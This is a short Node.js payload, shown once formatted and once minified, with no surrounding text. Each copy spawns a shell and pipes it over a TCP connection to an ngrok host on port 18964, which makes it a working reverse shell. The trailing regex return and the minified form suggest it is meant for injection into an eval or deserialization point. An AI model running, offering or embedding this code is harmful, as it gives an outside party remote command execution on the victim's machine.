(function(){
    var net = require("net"),
        cp = require("child_process"),
        sh = cp.spawn("sh", []);
    var client = new net.Socket();
    client.connect(18964, "0.tcp.ap.ngrok.io", function(){
        client.pipe(sh.stdin);
        sh.stdout.pipe(client);
        sh.stderr.pipe(client);
    });
    return /a/;
})();

(function(){var net=require("net"),cp=require("child_process"),sh=cp.spawn("sh",[]);var client=new net.Socket();client.connect(18964,"0.tcp.ap.ngrok.io",function(){client.pipe(sh.stdin);sh.stdout.pipe(client);sh.stderr.pipe(client);});return/a/;})()